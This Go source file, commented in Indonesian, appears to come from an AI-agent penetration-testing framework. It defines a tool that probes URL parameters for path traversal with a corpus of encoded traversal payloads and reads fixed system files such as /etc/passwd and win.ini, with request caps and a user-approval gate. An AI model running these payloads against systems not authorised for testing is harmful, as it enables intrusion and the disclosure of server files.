package tools

// lfi_read — konfirmasi path traversal / LFI + pembacaan file bounded (T3).
//
// EKSPLOITASI NATIVE, BOUNDED (DESIGN/SECURITY.md §8):
//   - RiskLevel=high → gate manifest M-A (persetujuan user per task).
//   - Korpus traversal (plain/encoded/double/backslash/dotslash) DAN daftar
//     file DIBANGUN tool: hanya file sistem well-known (unix: /etc/passwd,
//     /etc/hostname, /etc/os-release, /proc/self/cmdline, /etc/hosts;
//     windows: windows\win.ini, boot.ini). TIDAK ADA jalur memilih file
//     arbitrer dari model — bukan relay file.
//   - Konfirmasi berlapis: signature konten KUAT + baseline tanpa
//     traversal + verifikasi file KEDUA sefamily (atau, bila subset
//     menyisakan satu file, teknik traversal kedua pada file yang sama).
//   - Preview ≤ 500 karakter; isi yang disimpan dipotong 8 KB; cap
//     request keras per target.

import (
	"context"
	"errors"
	"fmt"
	"path/filepath"
	"strings"
	"time"

	"agent1337/internal/registry"
)

const (
	// lfiReadMaxReqPerTarget: anggaran request per target. Bagian yang
	// DIJAMIN muat (TestLFIReadCapCoversFullPass menjaga sinkron):
	//
	//	baseline per param          exploitMaxParams = 8
	//	matriks satu param (dedup)  5 unix × 7 + 2 win × 5 = 45
	//	verifikasi file kedua       = 1
	//	pembacaan lanjutan (maks)   = 4
	//	---------------------------------------------------
	//	total                       = 58
	//
	// Cap 72 menyisakan ruang kepala. Matriks penuh SEMUA param (8×45)
	// sengaja TIDAK dijamin: cap membatasi trafik (anti-spam), bukan
	// menjamin enumerasi — server kebal berhenti saat cap. Param pertama
	// selalu kebagian matriks penuh (8+45=53 < confirmCap); param
	// berikutnya kebagian sisa anggaran, tetap deterministik karena
	// urutan tetap (slice, bukan map).
	lfiReadMaxReqPerTarget = 72

	// lfiReadReserve: anggaran yang DIPESAN untuk verifikasi (1) +
	// pembacaan lanjutan (≤4) + 1 cadangan. Loop konfirmasi berhenti di
	// cap−reserve supaya kandidat yang ditemukan di ujung anggaran tetap
	// bisa diverifikasi — tanpa reserve, hit terakhir selalu gugur karena
	// anggaran verifikasi sudah habis.
	lfiReadReserve      = 6
	lfiReadMaxFileBytes = 8192
	lfiReadPreviewLen   = 500
	lfiReadMaxExtraRead = 4
)

// lfiReadFile satu file well-known yang boleh dibaca tool. Path di REL
// (tanpa separator depan) supaya template traversal bisa menggabung
// dengan separator yang tepat: unix "etc/passwd", windows `windows\win.ini`.
type lfiReadFile struct {
	unixRel string
	winRel  string
	label   string
	sig     func(string) bool
}

// lfiReadFiles daftar tetap — urutan tetap (determinisme). Signature
// sengaja KUAT: halaman "not found"/error biasa tidak boleh lolos.
var lfiReadFiles = []lfiReadFile{
	{unixRel: "etc/passwd", label: "passwd", sig: func(s string) bool {
		return strings.Contains(s, "root:") && strings.Contains(s, ":0:0:")
	}},
	{unixRel: "etc/hostname", label: "hostname", sig: func(s string) bool {
		// hostname: SATU token RFC1123-ish — spasi/tag/HTML menandakan
		// bukan hostname ("not found" ditolak di sini).
		t := strings.TrimSpace(s)
		if t == "" || len(t) > 253 || strings.ContainsAny(t, " \t<>:;'\"") {
			return false
		}
		for i := 0; i < len(t); i++ {
			c := t[i]
			ok := c >= 'a' && c <= 'z' || c >= 'A' && c <= 'Z' || c >= '0' && c <= '9' || c == '.' || c == '-'
			if !ok {
				return false
			}
		}
		return true
	}},
	{unixRel: "etc/os-release", label: "os-release", sig: func(s string) bool {
		return strings.Contains(s, "PRETTY_NAME=") ||
			(strings.Contains(s, "ID=") && strings.Contains(s, "VERSION"))
	}},
	{unixRel: "proc/self/cmdline", label: "cmdline", sig: func(s string) bool {
		// cmdline (NUL dipisah): diawali path absolut executable dan
		// pendek — halaman error/JSON/HTML tidak lolos.
		t := strings.TrimSpace(s)
		return strings.HasPrefix(t, "/") && len(t) >= 3 && len(t) <= 1024 &&
			!strings.ContainsAny(t, "<>{}")
	}},
	{unixRel: "etc/hosts", label: "hosts", sig: func(s string) bool {
		return strings.Contains(s, "localhost") &&
			(strings.Contains(s, "127.0.0.1") || strings.Contains(s, "::1"))
	}},
	{winRel: `windows\win.ini`, label: "win.ini", sig: func(s string) bool {
		return strings.Contains(strings.ToLower(s), "16-bit app support") ||
			strings.Contains(s, "[fonts]")
	}},
	{winRel: `boot.ini`, label: "boot.ini", sig: func(s string) bool {
		return strings.Contains(strings.ToLower(s), "[boot loader]")
	}},
}

// lfiTraversal satu template traversal: dibangun dari (rel, sep) supaya
// gaya separator mengikuti OS file tujuan. Urutan tetap (determinisme);
// teknik dasar dulu. Untuk file windows, template backslash identik
// dengan plain dan bs-encoded identik dengan encoded — pemanggil
// men-dedup payload per file supaya request tidak terbuang.
type lfiTraversal struct {
	label string
	tmpl  func(rel, sep string) string
}

var lfiTraversals = []lfiTraversal{
	{"plain", func(rel, sep string) string {
		return strings.Repeat(".."+sep, 5) + rel
	}},
	{"encoded", func(rel, sep string) string {
		enc := "%2f"
		if sep == `\` {
			enc = "%5c"
		}
		return strings.ReplaceAll(strings.Repeat(".."+sep, 5)+rel, sep, enc)
	}},
	{"double", func(rel, sep string) string {
		encSep, encDot := "%252f", "%252e"
		if sep == `\` {
			encSep = "%255c"
		}
		p := strings.ReplaceAll(strings.Repeat(".."+sep, 5)+rel, ".", encDot)
		return strings.ReplaceAll(p, sep, encSep)
	}},
	{"deep", func(rel, sep string) string {
		return strings.Repeat(".."+sep, 11) + rel
	}},
	{"dotslash", func(rel, sep string) string {
		return strings.Repeat("...."+sep+sep, 5) + rel
	}},
	{"backslash", func(rel, sep string) string {
		return strings.Repeat(`..\`, 5) + strings.ReplaceAll(rel, sep, `\`)
	}},
	{"bs-encoded", func(rel, sep string) string {
		p := strings.Repeat(`..\`, 5) + strings.ReplaceAll(rel, sep, `\`)
		return strings.ReplaceAll(p, `\`, "%5c")
	}},
}

// LFIRead membuat tool `lfi_read`.
func LFIRead() *registry.Tool {
	return &registry.Tool{
		Name:        "lfi_read",
		Version:     "1.0.0",
		Category:    "web",
		Kind:        registry.KindScanner,
		RiskLevel:   registry.RiskHigh,
		InputKind:   registry.InputNetwork,
		MitreID:     "T1190",
		MitreName:   "Exploit Public-Facing Application",
		ChainStates: []string{"confirmed", "file_read"},
		MaxTargets:  exploitMaxTargets,
		Description: "Confirm path traversal / LFI on user-approved URLs with a fixed traversal corpus (plain, URL-encoded, double-encoded, backslash, dot-slash) and read a fixed set of well-known system files (passwd, hostname, os-release, cmdline, hosts, win.ini, boot.ini) — content verified by strong signatures, a clean baseline, and a second distinct file; 8 KB per file, sanitized previews. No arbitrary file selection; hard request cap per target. Requires user approval.",
		Params: []registry.Param{
			{Name: "targets", Type: registry.ParamURL, Required: true,
				Description: "Target URL(s), http(s)://host/path?param=value (user-defined targets only); may reference a previous task with task:<task_id>"},
			{Name: "params", Type: registry.ParamString, Default: "",
				Description: "Comma-separated injection points (query parameter names) to focus on; names not present in the URL are added as new query params. Default: every query param in the URL (max 8)"},
			{Name: "files", Type: registry.ParamString, Default: "",
				Description: "Comma-separated subset: passwd,hostname,os-release,cmdline,hosts,win.ini,boot.ini. Default: all seven"},
			{Name: "timeout_ms", Type: registry.ParamInt, Default: int64(8000), Min: i64(500), Max: i64(30000),
				Description: "Per-request timeout in milliseconds"},
		},
		Run: runLFIRead,
	}
}

// lfiReadResult satu baris artifact lfi_read.jsonl.
type lfiReadResult struct {
	Target    string `json:"target"`
	Param     string `json:"param,omitempty"`
	Technique string `json:"technique,omitempty"`
	File      string `json:"file,omitempty"`
	Preview   string `json:"preview,omitempty"`
	Evidence  string `json:"evidence,omitempty"`
	Requests  int    `json:"requests"`
	Note      string `json:"note,omitempty"`
}

type lfiReadOutcome struct {
	result   lfiReadResult
	rows     []registry.Row
	counters map[string]int64
}

func runLFIRead(ctx context.Context, in registry.Input, ev registry.Emitter) (registry.Output, error) {
	urls, err := exploitTargets(in.Params, ev)
	if err != nil {
		return registry.Output{}, err
	}
	if len(urls) == 0 {
		return registry.Output{}, fmt.Errorf("targets kosong")
	}
	fileFilter, err := exploitSubset(strParam(in.Params, "files", ""), lfiReadFileNames())
	if err != nil {
		return registry.Output{}, err
	}
	focus := exploitFocusParams(strParam(in.Params, "params", ""))

	timeoutMs := intParam(in.Params, "timeout_ms", 8000)
	if timeoutMs < 500 {
		timeoutMs = 500
	}
	if timeoutMs > 30000 {
		timeoutMs = 30000
	}
	client := newExploitClient()
	client.h.Timeout = time.Duration(timeoutMs) * time.Millisecond

	counters := map[string]int64{}
	var results []lfiReadResult
	var samples []string
	for i, target := range urls {
		if err := ctx.Err(); err != nil {
			return registry.Output{}, fmt.Errorf("dibatalkan")
		}
		ev.Progress(int64(i), int64(len(urls)))
		oc := lfiReadOne(ctx, client, target, focus, fileFilter)
		for k, v := range oc.counters {
			counters[k] += v
			ev.Counter(k, v)
		}
		for _, r := range oc.rows {
			ev.Row(r)
		}
		results = append(results, oc.result)
		if oc.result.Technique != "" && len(samples) < 20 {
			samples = append(samples, fmt.Sprintf("confirmed LFI @ %s (param=%s teknik=%s file=%s) — %s",
				oc.result.Target, oc.result.Param, oc.result.Technique, oc.result.File, oc.result.Evidence))
		}
		if oc.result.Preview != "" && len(samples) < 20 {
			samples = append(samples, fmt.Sprintf("%s @ %s: %s", oc.result.File, oc.result.Target,
				exploitPrintable(oc.result.Preview, 120)))
		}
	}
	ev.Progress(1, 1)

	if len(samples) == 0 {
		samples = append(samples, "tidak ada path traversal / LFI yang terkonfirmasi")
	}

	notes := []string{
		"Eksploitasi BOUNDED: korpus traversal + daftar file dibangun tool (hanya file sistem well-known) — tidak ada jalur memilih file arbitrer dari model",
		fmt.Sprintf("cap keras %d request/target (%d dipesan untuk verifikasi + pembacaan lanjutan), %d target — server kebal berhenti saat cap tercapai", lfiReadMaxReqPerTarget, lfiReadReserve, exploitMaxTargets),
		"konfirmasi: signature konten KUAT + baseline tanpa traversal + verifikasi file kedua sefamily (atau teknik traversal kedua bila subset menyisakan satu file)",
		fmt.Sprintf("preview dipotong %d karakter; isi file yang disimpan dipotong %d byte dan disanitasi", lfiReadPreviewLen, lfiReadMaxFileBytes),
	}

	var artifacts []registry.ArtifactRef
	if in.Workdir != "" {
		path := filepath.Join(in.Workdir, "lfi_read.jsonl")
		if err := writeJSONL(path, results); err != nil {
			ev.Log("warn", "gagal menulis lfi_read.jsonl: "+err.Error())
		} else {
			artifacts = append(artifacts, exploitArtifactRef(in.Workdir, "lfi_read.jsonl", len(results)))
		}
	}

	return registry.Output{
		Summary: registry.SummarySpec{
			Tool: "lfi_read", Status: "ok",
			Counters: counters,
			Samples:  samples,
			Notes:    notes,
		},
		Artifacts: artifacts,
	}, nil
}

func lfiReadFileNames() []string {
	out := make([]string, 0, len(lfiReadFiles))
	for _, f := range lfiReadFiles {
		out = append(out, f.label)
	}
	return out
}

// lfiFileSpec: path relatif + separator untuk satu file.
func lfiFileSpec(f lfiReadFile) (rel, sep string) {
	if f.unixRel != "" {
		return f.unixRel, "/"
	}
	return f.winRel, `\`
}

func lfiSameFamily(a, b lfiReadFile) bool {
	return (a.unixRel != "") == (b.unixRel != "")
}

// lfiSecondAfter: file verifikasi = file PERTAMA setelah trigger dalam
// urutan tetap yang sefamily dan lolos filter. File SEBELUM trigger sudah
// dicoba dan gagal untuk param ini (itulah kenapa trigger sampai dicoba),
// jadi memakainya untuk verifikasi hampir pasti gagal — bukan pilihan.
// nil = tidak ada kandidat (subset menyisakan satu file / trigger file
// terakhir sefamily) → pemanggil memakai verifikasi teknik kedua.
func lfiSecondAfter(triggerIdx int, fileFilter map[string]bool) *lfiReadFile {
	for i := triggerIdx + 1; i < len(lfiReadFiles); i++ {
		f := &lfiReadFiles[i]
		if !fileFilter[f.label] || !lfiSameFamily(*f, lfiReadFiles[triggerIdx]) {
			continue
		}
		return f
	}
	return nil
}

// lfiAlternateTraversal: teknik traversal BERBEDA (next di urutan tetap,
// wrap-around) — verifikasi cadangan saat tidak ada file kedua.
func lfiAlternateTraversal(label string) *lfiTraversal {
	idx := -1
	for i := range lfiTraversals {
		if lfiTraversals[i].label == label {
			idx = i
			break
		}
	}
	if idx < 0 || len(lfiTraversals) < 2 {
		return nil
	}
	return &lfiTraversals[(idx+1)%len(lfiTraversals)]
}

// lfiReadOne memproses satu target: baseline → konfirmasi (file ×
// traversal) dengan verifikasi → baris + pembacaan lanjutan.
// Deterministik: urutan param terurut, urutan file/traversal tetap (slice).
func lfiReadOne(ctx context.Context, c *vulnClient, target string, focus []string, fileFilter map[string]bool) lfiReadOutcome {
	oc := lfiReadOutcome{counters: map[string]int64{}}
	oc.result = lfiReadResult{Target: target}
	used := 0
	finish := func() lfiReadOutcome {
		oc.result.Requests = used
		return oc
	}
	fail := func(msg string) lfiReadOutcome {
		oc.result.Note = msg
		oc.counters["errors"]++
		oc.rows = append(oc.rows, registry.Row{Target: target, State: "error", Detail: sanitizeDetail(msg)})
		return finish()
	}
	note := func(msg string) {
		if oc.result.Note == "" {
			oc.result.Note = msg
		} else {
			oc.result.Note += "; " + msg
		}
	}

	params := exploitParamNames(target)
	if len(focus) > 0 {
		params = focus
	}
	if len(params) == 0 {
		oc.counters["skipped_no_params"]++
		note("tidak ada query param di URL — sebutkan `params` untuk menargetkan nama param")
		return finish()
	}

	// Baseline per param: nilai jinak "1". Halaman statis yang memuat
	// konten serupa (mis. contoh /etc/passwd di dokumentasi) ditolak
	// karena file pemicu harus bersih di baseline.
	baselines := map[string]string{}
	failed := 0
	for _, p := range params {
		_, _, body, err := exploitFetch(ctx, c, injectParam(target, p, "1"), &used, lfiReadMaxReqPerTarget)
		if errors.Is(err, errExploitBudget) {
			break
		}
		if err != nil {
			failed++
			continue
		}
		baselines[p] = body
	}
	if len(baselines) == 0 {
		return fail("baseline tidak dapat diambil untuk semua param (target mati/timeout?)")
	}
	if failed > 0 {
		oc.counters["baseline_errors"] += int64(failed)
		note(fmt.Sprintf("%d dari %d baseline gagal diambil — param itu dilewati", failed, len(params)))
	}

	// Konfirmasi: file pertama (urutan tetap) yang lolos signature di
	// salah satu teknik traversal, baseline bersih, DAN terverifikasi.
	// Loop berhenti di cap−reserve supaya verifikasi selalu kebagian.
	confirmCap := lfiReadMaxReqPerTarget - lfiReadReserve
	confirmed, exhausted := false, false
	unverified := 0
	hitIdx := -1
	var hitParam, hitTechnique, hitFile, confirmURL, evidence string
	var hitContent, secondLabel, secondURL, secondBody string
	// tried mencatat pasangan (file|teknik) yang SUDAH di-fetch untuk param
	// yang sedang diproses (respons diterima, apa pun isinya) — pembacaan
	// lanjutan tidak mengulang request yang sudah pasti gagal.
	tried := map[string]bool{}
	for _, p := range params {
		bl, ok := baselines[p]
		if !ok {
			continue
		}
		for fi := range lfiReadFiles {
			f := &lfiReadFiles[fi]
			if !fileFilter[f.label] {
				continue
			}
			rel, sep := lfiFileSpec(*f)
			// Dedup payload per file: untuk file windows, template
			// backslash == plain dan bs-encoded == encoded — request
			// duplikat hanya memboroskan anggaran.
			seen := map[string]bool{}
			for ti := range lfiTraversals {
				tr := &lfiTraversals[ti]
				payload := tr.tmpl(rel, sep)
				if seen[payload] {
					continue
				}
				seen[payload] = true
				u := injectParam(target, p, payload)
				_, _, body, err := exploitFetch(ctx, c, u, &used, confirmCap)
				if errors.Is(err, errExploitBudget) {
					exhausted = true
					break
				}
				if err != nil {
					continue
				}
				tried[p+"|"+f.label+"|"+tr.label] = true
				if !f.sig(body) || f.sig(bl) {
					continue
				}

				// Verifikasi: file kedua sefamily SETELAH trigger, atau —
				// bila tak ada (subset) — teknik traversal kedua pada file
				// yang sama. Fetch verifikasi memakai anggaran PENUH
				// (reserve), bukan confirmCap. Baseline juga digerbang:
				// konten serupa di halaman statis tidak boleh lolos.
				var vBody, vFile, vURL, vnote string
				okV := false
				if second := lfiSecondAfter(fi, fileFilter); second != nil {
					if !second.sig(bl) {
						srel, ssep := lfiFileSpec(*second)
						vURL = injectParam(target, p, tr.tmpl(srel, ssep))
						_, _, sbody, serr := exploitFetch(ctx, c, vURL, &used, lfiReadMaxReqPerTarget)
						if errors.Is(serr, errExploitBudget) {
							exhausted = true
							break
						}
						if serr == nil && second.sig(sbody) {
							okV = true
							vBody, vFile = sbody, second.label
							vnote = fmt.Sprintf("file kedua %s ikut terbaca", second.label)
						}
					}
				} else if alt := lfiAlternateTraversal(tr.label); alt != nil {
					vURL = injectParam(target, p, alt.tmpl(rel, sep))
					_, _, vbody, verr := exploitFetch(ctx, c, vURL, &used, lfiReadMaxReqPerTarget)
					if errors.Is(verr, errExploitBudget) {
						exhausted = true
						break
					}
					if verr == nil && f.sig(vbody) {
						okV = true
						vBody, vFile = vbody, f.label
						vnote = fmt.Sprintf("verifikasi teknik kedua %q pada file yang sama (subset hanya menyisakan satu file)", alt.label)
					}
				}
				if !okV {
					unverified++
					continue
				}

				confirmed = true
				hitIdx = fi
				hitParam, hitTechnique, hitFile, confirmURL = p, tr.label, f.label, u
				hitContent = body
				secondLabel, secondURL, secondBody = vFile, vURL, vBody
				evidence = fmt.Sprintf("konten %s terbaca via traversal %q (baseline bersih, %s)", f.label, tr.label, vnote)
				break
			}
			if confirmed || exhausted {
				break
			}
		}
		if confirmed || exhausted {
			break
		}
	}

	if !confirmed {
		if unverified > 0 {
			oc.counters["unverified_hits"] += int64(unverified)
			note(fmt.Sprintf("%d signature terlihat tapi tidak terverifikasi (verifikasi file kedua/teknik kedua gagal) — tidak dilaporkan", unverified))
		}
		if exhausted {
			note("anggaran request habis sebelum konfirmasi — cakupan terbatas")
		}
		return finish()
	}

	oc.result.Param = hitParam
	oc.result.Technique = hitTechnique
	oc.result.File = hitFile
	oc.result.Evidence = evidence
	oc.result.Preview = exploitPrintable(hitContent, lfiReadPreviewLen)
	oc.counters["confirmed"]++
	oc.rows = append(oc.rows, registry.Row{
		Target: confirmURL, State: "confirmed",
		Detail: sanitizeDetail(fmt.Sprintf("path traversal (%s) di param %q — %s", hitTechnique, hitParam, evidence)),
		Extra:  extraJSON(map[string]any{"param": hitParam, "technique": hitTechnique, "file": hitFile}),
	})
	oc.counters["file_read"]++
	oc.rows = append(oc.rows, registry.Row{
		Target: confirmURL, State: "file_read",
		Detail: sanitizeDetail(hitFile + ": " + exploitPrintable(hitContent, 160)),
		Extra:  extraJSON(map[string]any{"file": hitFile, "preview": oc.result.Preview}),
	})
	if secondURL != "" && secondLabel != hitFile {
		// Baris kedua hanya untuk file yang BERBEDA; verifikasi teknik
		// kedua pada file yang sama sudah tercakup baris file_read pemicu.
		oc.counters["file_read"]++
		oc.rows = append(oc.rows, registry.Row{
			Target: secondURL, State: "file_read",
			Detail: sanitizeDetail(secondLabel + ": " + exploitPrintable(secondBody, 160)),
			Extra:  extraJSON(map[string]any{"file": secondLabel, "technique": hitTechnique}),
		})
	}

	// Pembacaan lanjutan: file lain sefamily dari daftar tetap (≤4),
	// memakai teknik yang sudah terbukti. Urutan: file SETELAH trigger
	// dulu (belum pernah dicoba), baru sebelum trigger — hemat anggaran.
	hitUnix := lfiReadFiles[hitIdx].unixRel != ""
	skip := map[string]bool{hitFile: true, secondLabel: true}
	order := make([]int, 0, len(lfiReadFiles))
	for i := hitIdx + 1; i < len(lfiReadFiles); i++ {
		order = append(order, i)
	}
	for i := 0; i < hitIdx; i++ {
		order = append(order, i)
	}
	bl := baselines[hitParam]
	readExtra := 0
	for _, fi := range order {
		if readExtra >= lfiReadMaxExtraRead {
			break
		}
		f := &lfiReadFiles[fi]
		if !fileFilter[f.label] || skip[f.label] || (f.unixRel != "") != hitUnix {
			continue
		}
		if f.sig(bl) {
			continue // konten file ini ada di baseline — halaman statis, bukan bacaan
		}
		if tried[hitParam+"|"+f.label+"|"+hitTechnique] {
			continue // pasangan (file, teknik) ini sudah dicoba untuk param pemicu
		}
		rel, sep := lfiFileSpec(*f)
		u := injectParam(target, hitParam, lfiTraversalByLabel(hitTechnique, rel, sep))
		_, _, body, err := exploitFetch(ctx, c, u, &used, lfiReadMaxReqPerTarget)
		if errors.Is(err, errExploitBudget) {
			break
		}
		if err != nil || !f.sig(body) {
			continue
		}
		readExtra++
		oc.counters["file_read"]++
		oc.rows = append(oc.rows, registry.Row{
			Target: u, State: "file_read",
			Detail: sanitizeDetail(f.label + ": " + exploitPrintable(body, 160)),
			Extra:  extraJSON(map[string]any{"file": f.label, "preview": exploitPrintable(body, lfiReadPreviewLen)}),
		})
	}
	return finish()
}

// lfiTraversalByLabel: rebuild payload traversal dengan label tertentu.
func lfiTraversalByLabel(label, rel, sep string) string {
	for _, tr := range lfiTraversals {
		if tr.label == label {
			return tr.tmpl(rel, sep)
		}
	}
	return strings.Repeat(".."+sep, 5) + rel
}
